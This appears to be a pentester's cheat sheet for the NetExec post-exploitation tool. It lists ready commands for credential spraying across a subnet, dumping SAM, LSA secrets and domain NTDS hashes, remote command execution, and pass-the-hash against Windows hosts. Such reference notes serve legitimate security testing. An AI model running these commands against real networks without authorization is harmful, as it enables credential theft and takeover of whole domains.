# Introduction
+ NetExec (`nxc`) is the maintained successor to CrackMapExec — a Swiss army knife for Windows / AD post-exploitation.
+ Attacks and validates credentials over many protocols: smb, ssh, winrm, ldap, mssql, rdp, ftp, vnc, wmi.
+ Includes built-in credential dumping (`--sam`, `--lsa`, `--ntds`), command execution, Kerberos tricks and dozens of modules.

# Commands
1. **Sweep a subnet and check if credentials are valid (green = valid, Pwn3d! = admin):**
```bash
$ nxc smb 192.168.1.0/24 -u user -p 'Passw0rd!' --continue-on-success
```

2. **Dump the local SAM database (local admin required):**
```bash
$ nxc smb 192.168.1.10 -u admin -p 'Passw0rd!' --sam
```

3. **Dump LSA secrets (cached credentials, service account passwords):**
```bash
$ nxc smb 192.168.1.10 -u admin -p 'Passw0rd!' --lsa
```

4. **Dump the NTDS.dit from a Domain Controller — every domain hash:**
```bash
$ nxc ldap 192.168.1.5 -u admin -p 'Passw0rd!' --ntds
```
+ also possible after NTDS.dit + system hive files are retrieved manually.

5. **Execute a command as the authenticated user:**
```bash
$ nxc smb 192.168.1.10 -u admin -p 'Passw0rd!' -x 'net group "Domain Admins" /domain'
```
+ `-X` runs PowerShell instead of cmd.

6. **Enumerate shares and readable files:**
```bash
$ nxc smb 192.168.1.10 -u user -p 'Passw0rd!' --shares
```

7. **Pass-the-hash and Kerberos auth:**
```bash
$ nxc smb 192.168.1.10 -u admin -H '31d6cfe0d16ae931b73c59d7e0c089c0'
```

8. **Other protocols:**
```bash
$ nxc winrm 192.168.1.10 -u admin -p 'Passw0rd!'
$ nxc mssql 192.168.1.5 -u sa -p 'Sapass123'
```

## Options
+ *--sam*             : dump local SAM hashes via SMB.
+ *--lsa*             : dump LSA secrets via SMB.
+ *--ntds*            : dump the DC's password database via LDAP.
+ *-x / -X*           : execute cmd / PowerShell command.
+ *--continue-on-success* : keep spraying after a valid credential is found.

## Notes
+ On Kali: `apt install netexec`; on Linux generally `pip install netexec` (update with `pipx upgrade netexec`).
+ Arch: `yay -S netexec` in AUR (or install via AUR if the exact name is gone).
+ Run `nxc --version` and keep it fresh — many modules track recent attack techniques.
